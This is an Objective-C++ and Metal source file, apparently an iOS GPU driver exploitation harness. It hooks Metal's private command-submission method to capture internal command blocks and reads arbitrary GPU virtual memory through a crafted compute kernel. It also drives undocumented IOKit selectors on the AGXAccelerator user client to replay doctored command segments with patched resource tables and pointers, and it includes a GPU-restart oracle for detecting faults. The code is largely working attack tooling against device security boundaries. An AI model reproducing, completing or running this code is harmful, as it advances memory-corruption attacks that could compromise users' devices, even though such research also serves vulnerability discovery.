#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#import <objc/runtime.h>
#import <objc/message.h>
#include <mach/mach.h>
#include <mach/vm_region.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

static int safe_read(const void* src, void* dst, size_t n) {
    mach_vm_size_t rsz = 0; mach_vm_address_t ra = (mach_vm_address_t)src;
    vm_region_basic_info_data_64_t info; mach_msg_type_number_t c = VM_REGION_BASIC_INFO_COUNT_64; mach_port_t port;
    if (vm_region_64(mach_task_self(), (vm_address_t*)&ra, (vm_size_t*)&rsz, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&info, &c, &port) != KERN_SUCCESS) return 0;
    if (!(info.protection & VM_PROT_READ)) return 0;
    if ((uintptr_t)src < (uintptr_t)ra || (uintptr_t)src + n > (uintptr_t)ra + rsz) return 0;
    memcpy(dst, src, n); return 1;
}


// Userspace GPU-restart oracle: AGXAcceleratorG18P publishes PerformanceStatistics
// with recoveryCount. Reading it before/after a submission tells us whether the
// GPU restarted, without needing idevicesyslog (which fails on network pairing).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

static uint64_t rwRegionLen(const void* p) {
    uint64_t cur = (uint64_t)p, total = 0;
    for (int i = 0; i < 64; i++) {
        vm_address_t a = cur; vm_size_t sz = 0;
        vm_region_basic_info_data_64_t info; mach_msg_type_number_t c = VM_REGION_BASIC_INFO_COUNT_64; mach_port_t port;
        if (vm_region_64(mach_task_self(), &a, &sz, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&info, &c, &port) != KERN_SUCCESS) break;
        if (a != cur || !(info.protection & VM_PROT_READ) || !(info.protection & VM_PROT_WRITE)) break;
        total += sz; cur += sz;
    }
    return total;
}

typedef void (*SubmitFn)(id, SEL, void*, unsigned long long);
static SubmitFn origSubmit = NULL;
static volatile int gDone = 0;
static int gIntercept = 0;
static uint8_t gShA[0x4000], gShB[0x4000];

static void hookedSubmit(id self, SEL _cmd, void* cbs, unsigned long long count) {
    if (!gIntercept || count != 1) { origSubmit(self, _cmd, cbs, count); return; }
    id cb = ((__unsafe_unretained id*)cbs)[0];
    memset(gShA, 0, sizeof(gShA)); memset(gShB, 0, sizeof(gShB));
    for (int off = 8; off < 0x600; off += 8) {
        uint64_t st = 0;
        if (!safe_read((char*)(__bridge void*)cb + off, &st, 8) || !st) continue;
        uint64_t r20=0, r28=0, r60=0, r68=0;
        if (!safe_read((void*)(st+0x20), &r20, 8) || !safe_read((void*)(st+0x28), &r28, 8) ||
            !safe_read((void*)(st+0x60), &r60, 8) || !safe_read((void*)(st+0x68), &r68, 8)) continue;
        if (!r20 || !r28 || !r60 || !r68) continue;
        if (!safe_read((void*)r28, gShA, 0x4000) || !safe_read((void*)r68, gShB, 0x4000)) continue;
        break;
    }
    gDone++;
    origSubmit(self, _cmd, cbs, count);
}

static const char* kReadMSL = R"MSL(
#include <metal_stdlib>
using namespace metal;
kernel void rdwords(device uint32_t* dst [[buffer(0)]], constant uint64_t& srcAddr [[buffer(1)]], constant uint32_t& n [[buffer(2)]], uint tid [[thread_position_in_grid]]) {
    if (tid >= n) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)(srcAddr + (uint64_t)tid * 4);
    dst[tid] = atomic_fetch_add_explicit(p, 0u, memory_order_relaxed);
}
)MSL";

static id<MTLComputePipelineState> gRdPso = nil;

// Read exactly one 16KB page; returns 1 on Completed, 0 on Error/timeout.
static int readGpuPage16K(id<MTLDevice> dev, id<MTLCommandQueue> q, uint64_t pageVA, uint32_t* outPage) {
    const uint32_t NWORDS = 4096; // 16KB
    id<MTLBuffer> out = [dev newBufferWithLength:NWORDS*4 options:MTLResourceStorageModeShared];
    memset(out.contents, 0, NWORDS*4);
    @autoreleasepool {
        id<MTLCommandBuffer> cb = [q commandBuffer];
        id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
        [e setComputePipelineState:gRdPso];
        [e setBuffer:out offset:0 atIndex:0];
        [e setBytes:&pageVA length:8 atIndex:1];
        uint32_t n = NWORDS;
        [e setBytes:&n length:4 atIndex:2];
        [e dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
        [e endEncoding];
        [cb commit];
        for (int w = 0; w < 600 && cb.status < MTLCommandBufferStatusCompleted; w++) usleep(2*1000);
        if (cb.status != MTLCommandBufferStatusCompleted) {
            logline("  page %#llx read failed status=%ld err=%s\n", (unsigned long long)pageVA, (long)cb.status,
                    cb.error ? [[cb.error description] UTF8String] : "-");
            usleep(300*1000); // allow GPURestart to settle if faulted
            return 0;
        }
    }
    memcpy(outPage, out.contents, NWORDS*4);
    return 1;
}

struct Capture {
    uint8_t hdr[0x400];
    uint32_t hdrLen;
    uint8_t block[0x358];
    uint32_t sz;
    uint64_t targetVA;
    uint64_t minVA, maxVA;
    uint32_t bOffInShA;
    uint32_t origShB[16];
};

static bool findBlock(const uint8_t* shA, const uint8_t* shB, Capture* cap) {
    for (uint32_t off = 0; off < 0x400; off += 4) {
        uint32_t op = *(const uint32_t*)(shA + off);
        uint32_t sz = *(const uint32_t*)(shA + off + 4);
        if (op == 0x10000 && sz >= 0x330 && sz <= 0x358) {
            cap->hdrLen = off < 0x400 ? off : 0;
            if (cap->hdrLen) memcpy(cap->hdr, shA, cap->hdrLen);
            memcpy(cap->block, shA + off, 0x358);
            cap->sz = sz;
            cap->bOffInShA = off;
            memcpy(cap->origShB, shB, sizeof(cap->origShB));
            cap->targetVA = *(uint64_t*)(cap->block + 0x340);
            cap->minVA = ~0ULL; cap->maxVA = 0;
            uint32_t vaOffs[8] = {0xc8,0x120,0x128,0x138,0x140,0x148,0x150,0x340};
            for (int k = 0; k < 8; k++) {
                uint64_t v = *(uint64_t*)(cap->block + vaOffs[k]);
                if (v < cap->minVA) cap->minVA = v;
                if (v + 0x1000 > cap->maxVA) cap->maxVA = v + 0x1000;
            }
            return true;
        }
    }
    return false;
}

static uint32_t gPageBuf[4096];
#define OWN_SIZE 0x1000000ULL  // 16MB: covers wbase..wbase+0x1000000 (includes 0x200... region)
#define GPU_VA_LO 0x10000000000ULL
#define GPU_VA_HI 0x40000000000ULL

static bool isGpuVA(uint64_t v) {
    return v >= GPU_VA_LO && v < GPU_VA_HI && (v & 0xfff) < 0x1000; // any GPU VA
}

static void runTest(int idx, const char* name, Capture* cap, id<MTLDevice> dev, id<MTLCommandQueue> q, io_service_t svc) {
    uint64_t wbase = 0x10000000000ULL;
    uint32_t vaOffs[8] = {0xc8,0x120,0x128,0x138,0x140,0x148,0x150,0x340};

    logline("[%s] block off=%#x sz=%#x hdrLen=%#x targetVA=%#llx minVA=%#llx maxVA=%#llx\n",
            name, cap->bOffInShA, cap->sz, cap->hdrLen, (unsigned long long)cap->targetVA,
            (unsigned long long)cap->minVA, (unsigned long long)cap->maxVA);
    for (int k = 0; k < 8; k++) {
        logline("[%s]   va[%d] @+%#x = %#llx\n", name, k, vaOffs[k], (unsigned long long)*(uint64_t*)(cap->block + vaOffs[k]));
    }
    logline("[%s] orig shB u32[0..15]:", name);
    for (int i = 0; i < 16; i++) logline(" %08x", cap->origShB[i]);
    logline("\n");

    // Collect candidate 16KB pages: base page + 4 pages (-0x4000..+0xc000) around each VA field.
    uint64_t candPages[512]; int nCand = 0;
    auto addPage = [&](uint64_t p) {
        p &= ~0x3fffULL;
        if (p < GPU_VA_LO || p >= GPU_VA_LO + OWN_SIZE) return;
        for (int i = 0; i < nCand; i++) if (candPages[i] == p) return;
        if (nCand < 512) candPages[nCand++] = p;
    };
    addPage(wbase);
    for (int k = 0; k < 8; k++) {
        uint64_t va = *(uint64_t*)(cap->block + vaOffs[k]);
        for (int d = -1; d <= 3; d++) addPage((va & ~0x3fffULL) + (uint64_t)((int64_t)d * 0x4000));
    }

    // Store page cache locally: map page VA -> buffer slot
    const int MAX_SLOTS = 512;
    uint8_t* pageData = (uint8_t*)calloc(MAX_SLOTS, 0x4000);
    int pageOk[MAX_SLOTS]; memset(pageOk, 0, sizeof(pageOk));
    uint64_t slotVA[MAX_SLOTS]; int nSlots = 0;
    auto findSlot = [&](uint64_t p) -> int {
        for (int i = 0; i < nSlots; i++) if (slotVA[i] == p) return i;
        return -1;
    };
    int okPages = 0, failPages = 0;
    for (int i = 0; i < nCand; i++) {
        if (nSlots >= MAX_SLOTS) break;
        if (readGpuPage16K(dev, q, candPages[i], gPageBuf)) {
            memcpy(pageData + nSlots*0x4000, gPageBuf, 0x4000);
            pageOk[nSlots] = 1; slotVA[nSlots] = candPages[i]; nSlots++;
            okPages++;
        } else {
            pageOk[nSlots] = 0; slotVA[nSlots] = candPages[i]; nSlots++;
            failPages++;
        }
    }
    logline("[%s] round1 pages ok=%d fail=%d (cand=%d)\n", name, okPages, failPages, nCand);

    // Scan read pages for GPU VAs in 0x100..0x400 range and fetch their pages (2 expansion passes)
    for (int pass = 0; pass < 2; pass++) {
        int nCand2 = 0;
        uint64_t extraPages[512];
        for (int s = 0; s < nSlots; s++) {
            if (!pageOk[s]) continue;
            uint64_t* qw = (uint64_t*)(pageData + s*0x4000);
            for (int j = 0; j < 2048; j++) {
                uint64_t v = qw[j];
                if (v >= GPU_VA_LO && v < GPU_VA_LO + OWN_SIZE) {
                    uint64_t p = v & ~0x3fffULL;
                    if (findSlot(p) < 0) {
                        BOOL dup = NO;
                        for (int e = 0; e < nCand2; e++) if (extraPages[e] == p) dup = YES;
                        if (!dup && nCand2 < 512) extraPages[nCand2++] = p;
                    }
                }
            }
        }
        // Also scan the block itself for GPU VAs not in our page set
        {
            uint64_t* qw = (uint64_t*)cap->block;
            for (int j = 0; j < (int)(sizeof(cap->block)/8); j++) {
                uint64_t v = qw[j];
                if (v >= GPU_VA_LO && v < GPU_VA_LO + OWN_SIZE) {
                    uint64_t p = v & ~0x3fffULL;
                    if (findSlot(p) < 0) {
                        BOOL dup = NO;
                        for (int e = 0; e < nCand2; e++) if (extraPages[e] == p) dup = YES;
                        if (!dup && nCand2 < 512) extraPages[nCand2++] = p;
                    }
                }
            }
        }
        logline("[%s] pass%d found %d extra pages referenced\n", name, pass+1, nCand2);
        if (nCand2 == 0) break;
        for (int i = 0; i < nCand2 && nSlots < MAX_SLOTS; i++) {
            if (readGpuPage16K(dev, q, extraPages[i], gPageBuf)) {
                memcpy(pageData + nSlots*0x4000, gPageBuf, 0x4000);
                pageOk[nSlots] = 1; slotVA[nSlots] = extraPages[i]; nSlots++; okPages++;
            } else {
                pageOk[nSlots] = 0; slotVA[nSlots] = extraPages[i]; nSlots++; failPages++;
            }
        }
    }
    logline("[%s] final: total pages ok=%d fail=%d slots=%d\n", name, okPages, failPages, nSlots);

    // Save page dump to Documents for offline analysis
    {
        NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *fn = [NSString stringWithFormat:@"pages_%s.bin", name];
        NSString *path = [docs stringByAppendingPathComponent:fn];
        FILE* pf = fopen([path UTF8String], "wb");
        if (pf) {
            // header: nSlots, then per slot: VA(8), ok(4), pad(4), data(0x4000)
            uint32_t ns = nSlots; fwrite(&ns, 4, 1, pf);
            uint32_t pad = 0; fwrite(&pad, 4, 1, pf);
            for (int s = 0; s < nSlots; s++) {
                fwrite(&slotVA[s], 8, 1, pf);
                uint32_t ok = pageOk[s]; fwrite(&ok, 4, 1, pf);
                fwrite(&pad, 4, 1, pf);
                fwrite(pageData + s*0x4000, 0x4000, 1, pf);
            }
            fclose(pf);
            logline("[%s] saved %d pages to %s\n", name, nSlots, [fn UTF8String]);
        }
        // Also save block
        NSString *bfn = [NSString stringWithFormat:@"block_%s.bin", name];
        FILE* bf = fopen([[docs stringByAppendingPathComponent:bfn] UTF8String], "wb");
        if (bf) { fwrite(cap->block, sizeof(cap->block), 1, bf); fclose(bf); }
    }

    // Fresh raw connection
    io_connect_t c = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &c);
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    uint64_t qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {qid, nqId};
    IOConnectCallMethod(c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    uint8_t* shA = (uint8_t*)*(uint64_t*)oA; uint32_t ridA = *(uint32_t*)(oA + 12);
    uint8_t* shB = (uint8_t*)*(uint64_t*)oB; uint32_t ridB = *(uint32_t*)(oB + 12);

    uint64_t ownSize = OWN_SIZE; // 16MB
    uint8_t rIn[0x68] = {0};
    const uint8_t baseBytes[] = {0x00,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
    memcpy(rIn, baseBytes, sizeof(baseBytes));
    *(uint64_t*)(rIn + 0x38) = ownSize; *(uint64_t*)(rIn + 0x40) = ownSize; *(uint64_t*)(rIn + 0x48) = ownSize;
    uint8_t rOut[0x200] = {0}; size_t rOutSz = 0x200;
    kern_return_t kr8 = IOConnectCallMethod(c, 8, NULL, 0, rIn, 0x68, NULL, NULL, rOut, &rOutSz);
    uint64_t ownVA = *(uint64_t*)rOut, ownCPU = *(uint64_t*)(rOut + 0x08);
    uint32_t ownRid = *(uint32_t*)(rOut + 0x24);
    uint64_t cpuMapped = ownCPU ? rwRegionLen((void*)ownCPU) : 0;
    logline("[%s] raw conn=%#x open=%#x qid=%llu kr8=%#x ownVA=%#llx ownCPU=%#llx ownRid=%u cpuMapped=%llu\n",
            name, c, kr, (unsigned long long)qid, kr8, (unsigned long long)ownVA, (unsigned long long)ownCPU,
            ownRid, (unsigned long long)cpuMapped);

    int64_t delta = (int64_t)(ownVA - wbase);
    // Copy each successfully read page into ownCPU + (pageVA - wbase)
    int copied = 0, skipped = 0;
    for (int s = 0; s < nSlots; s++) {
        if (!pageOk[s]) continue;
        uint64_t off = slotVA[s] - wbase;
        if (off + 0x4000 <= cpuMapped) { memcpy((void*)(ownCPU + off), pageData + s*0x4000, 0x4000); copied++; }
        else skipped++;
    }
    logline("[%s] copied %d pages, skipped %d (outside ownCPU)\n", name, copied, skipped);

    // TARGETED rid-table repair (v15).
    // The block's +0x120 / +0x128 are pointers to u16 rid tables living in GPU memory.
    // 0x855c4a4 reads [ptr + index*2]; 0xa0798d0 looks the rid up in THIS connection.
    // Metal's table at +0x128 holds private rids (0x160 / 0x6000 / 0x4000) that do not
    // exist here -> GPU fault. Earlier v10 zeroed u16s blindly across whole pages and
    // corrupted legitimate data. Here we only touch the exact table slots the block
    // actually points at, for the exact entry count the block declares.
    {
        uint32_t nIB = *(uint32_t*)(cap->block + 0x88);   // indirect-buffer count
        if (nIB == 0 || nIB > 64) nIB = 4;
        int fixed = 0;
        for (int t = 0; t < 2; t++) {
            uint64_t tblVA = *(uint64_t*)(cap->block + (t == 0 ? 0x120 : 0x128));
            if (tblVA < GPU_VA_LO || tblVA >= GPU_VA_LO + OWN_SIZE) continue;
            uint64_t base = (tblVA + delta) - ownVA;
            for (uint32_t k = 0; k < nIB; k++) {
                uint64_t o = base + k*2;
                if (o + 2 > cpuMapped) break;
                uint16_t* slot = (uint16_t*)(ownCPU + o);
                uint16_t old = *slot;
                if (old != 0) {
                    *slot = 0;   // rid 0 => direct-VA path, no resource lookup
                    logline("[%s] ridfix tbl%d[%u] @own+%#llx: %#x -> 0\n", name, t, k,
                            (unsigned long long)o, old);
                    fixed++;
                }
            }
        }
        logline("[%s] targeted ridfix: nIB=%u fixed=%d slots\n", name, nIB, fixed);
    }

    // Patch pointers in block and copied pages if delta != 0
    uint8_t blk[0x358];
    memcpy(blk, cap->block, sizeof(blk));
    logline("[%s] block kept unmodified (rid repair done in copied pages)\n", name);
    if (delta != 0) {
        int patched = 0;
        for (uint64_t off = 0; off + 0x4000 <= cpuMapped; off += 8) {
            uint64_t* p = (uint64_t*)(ownCPU + off);
            if (*p >= GPU_VA_LO && *p < GPU_VA_LO + OWN_SIZE) { *p = (uint64_t)((int64_t)*p + delta); patched++; }
        }
        logline("[%s] patched %d qwords in ownCPU by delta=%lld\n", name, patched, (long long)delta);
        for (int k = 0; k < 8; k++) {
            uint64_t* p = (uint64_t*)(blk + vaOffs[k]);
            *p = (uint64_t)((int64_t)*p + delta);
        }
    }

    // Prefill target with 0x11
    uint64_t targetVA = cap->targetVA + delta;
    uint64_t targetOff = cap->targetVA - wbase;
    if (targetOff + 256 <= cpuMapped) memset((void*)(ownCPU + targetOff), 0x11, 256);
    logline("[%s] prefilled target ownVA+%#llx with 0x11\n", name, targetOff);

    // Clean type 0 segment: original header (if hdrLen>0, place block at bOffInShA) + block ONLY, no SignalEvent.
    memset(shA, 0, 0x4000); memset(shB, 0, 0x1000);
    uint32_t startOff = cap->hdrLen ? cap->bOffInShA : 0;
    uint32_t endOff = startOff + cap->sz;
    if (startOff) memcpy(shA, cap->hdr, cap->hdrLen);
    memcpy(shA + startOff, blk, cap->sz);

    // Single-descriptor shB (v5 layout that got status=0): zero everything, set count/flags/start/end.
    memset(shB, 0, 0x1000);
    *(uint32_t*)(shB + 8) = 1;
    *(uint32_t*)(shB + 12) = 0x80000000;
    *(uint32_t*)(shB + 0x18) = startOff;
    *(uint32_t*)(shB + 0x1c) = endOff;
    *(uint32_t*)(shB + 0x20) = 0;        // extraSize = 0
    *(uint32_t*)(shB + 0x2c) = 0;        // n_extra = 0

    uint8_t rec[0x40] = {0}; *(uint32_t*)rec = ridA; *(uint32_t*)(rec + 4) = ridB;
    uint64_t si[4] = {qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    uint64_t rcBefore = readRecoveryCount();
    struct timespec ts0, ts1;
    clock_gettime(CLOCK_MONOTONIC, &ts0);
    kern_return_t ks = IOConnectCallMethod(c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    clock_gettime(CLOCK_MONOTONIC, &ts1);
    double submitMs = (ts1.tv_sec - ts0.tv_sec)*1000.0 + (ts1.tv_nsec - ts0.tv_nsec)/1e6;
    logline("[%s] sel25 start=%#x end=%#x kr=%#x status=%llu submit=%.1fms recoveryBefore=%llu\n",
            name, startOff, endOff, ks, (unsigned long long)so[0], submitMs, (unsigned long long)rcBefore);

    for (int t = 0; t < 10; t++) {
        usleep(100 * 1000);
        uint32_t v0=0, v1=0, v2=0;
        if (targetOff + 16 <= cpuMapped) {
            uint32_t* tp = (uint32_t*)(ownCPU + targetOff);
            v0 = tp[0]; v1 = tp[1]; v2 = tp[2];
        }
        logline("[%s] t=%dms target=%08x %08x %08x (changed=%d)\n", name, (t+1)*100, v0, v1, v2, v0 != 0x11111111);
        if (v0 != 0x11111111 && t >= 3) break;
    }
    uint64_t rcAfter = readRecoveryCount();
    logline("[%s] GPU_FAULT_ORACLE recoveryBefore=%llu recoveryAfter=%llu delta=%lld (delta>0 => GPU restarted)\n",
            name, (unsigned long long)rcBefore, (unsigned long long)rcAfter,
            (rcBefore == UINT64_MAX || rcAfter == UINT64_MAX) ? -1LL : (long long)(rcAfter - rcBefore));
    logline("[%s] finished (conn kept open)\n", name);
    (void)targetVA;
}

static void runExperiment() {
    @autoreleasepool {
        NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        lf = fopen([[docs stringByAppendingPathComponent:@"sc_fullflat.log"] UTF8String], "w");
        logline("SC_FULLFLAT v4 begin\n");

        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        id<MTLCommandQueue> q = [dev newCommandQueue];
        Class cls = [q class]; Method m = NULL;
        while (cls && !m) {
            Method found = class_getInstanceMethod(cls, NSSelectorFromString(@"_submitCommandBuffers:count:"));
            Method sm = class_getSuperclass(cls) ? class_getInstanceMethod(class_getSuperclass(cls), NSSelectorFromString(@"_submitCommandBuffers:count:")) : NULL;
            if (found && (!sm || method_getImplementation(found) != method_getImplementation(sm))) m = found;
            if (!m) cls = class_getSuperclass(cls);
        }
        origSubmit = (SubmitFn)method_getImplementation(m);
        method_setImplementation(m, (IMP)hookedSubmit);

        NSError* err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:@"#include <metal_stdlib>\nusing namespace metal; kernel void k(device uint32_t* p [[buffer(0)]], uint i [[thread_position_in_grid]]) { p[i] = 0x42420000u | i; }" options:nil error:&err];
        id<MTLComputePipelineState> pso = [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"k"] error:&err];
        id<MTLLibrary> rlib = [dev newLibraryWithSource:[NSString stringWithUTF8String:kReadMSL] options:nil error:&err];
        gRdPso = [dev newComputePipelineStateWithFunction:[rlib newFunctionWithName:@"rdwords"] error:&err];
        logline("pipelines: pso=%p rdpso=%p err=%s\n", pso, gRdPso, err ? [[err description] UTF8String] : "-");

        Capture capBlit, capComp;
        memset(&capBlit, 0, sizeof(capBlit)); memset(&capComp, 0, sizeof(capComp));

        id<MTLBuffer> bB = [dev newBufferWithLength:256 options:MTLResourceStorageModeShared];
        memset(bB.contents, 0x11, 256);
        int before = gDone; gIntercept = 1;
        id<MTLCommandBuffer> cb1 = [q commandBuffer];
        id<MTLBlitCommandEncoder> be = [cb1 blitCommandEncoder];
        [be fillBuffer:bB range:NSMakeRange(0, 256) value:0x43];
        [be endEncoding];
        [cb1 commit];
        for (int w=0; w<300 && gDone==before; w++) usleep(5*1000);
        gIntercept = 0;
        for (int w=0; w<500 && cb1.status < MTLCommandBufferStatusCompleted; w++) usleep(5*1000);
        bool okB = findBlock(gShA, gShB, &capBlit);
        logline("blit captured: ok=%d cbStatus=%ld capTargetVA=%#llx\n", okB, (long)cb1.status, (unsigned long long)capBlit.targetVA);

        id<MTLBuffer> bC = [dev newBufferWithLength:256 options:MTLResourceStorageModeShared];
        memset(bC.contents, 0x11, 256);
        before = gDone; gIntercept = 1;
        id<MTLCommandBuffer> cb2 = [q commandBuffer];
        id<MTLComputeCommandEncoder> ce = [cb2 computeCommandEncoder];
        [ce setComputePipelineState:pso];
        [ce setBuffer:bC offset:0 atIndex:0];
        [ce dispatchThreads:MTLSizeMake(16,1,1) threadsPerThreadgroup:MTLSizeMake(16,1,1)];
        [ce endEncoding];
        [cb2 commit];
        for (int w=0; w<300 && gDone==before; w++) usleep(5*1000);
        gIntercept = 0;
        for (int w=0; w<500 && cb2.status < MTLCommandBufferStatusCompleted; w++) usleep(5*1000);
        bool okC = findBlock(gShA, gShB, &capComp);
        logline("comp captured: ok=%d cbStatus=%ld capTargetVA=%#llx\n", okC, (long)cb2.status, (unsigned long long)capComp.targetVA);

        io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
        if (okB) runTest(0, "blit", &capBlit, dev, q, svc);
        if (okC) runTest(1, "comp", &capComp, dev, q, svc);

        logline("SC_FULLFLAT v4 all done (exiting cleanly)\n");
        fclose(lf); lf = NULL;
        _exit(0);
    }
}

int main() {
    @autoreleasepool {
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            runExperiment();
        });
        CFRunLoopRun();
        return 0;
    }
}
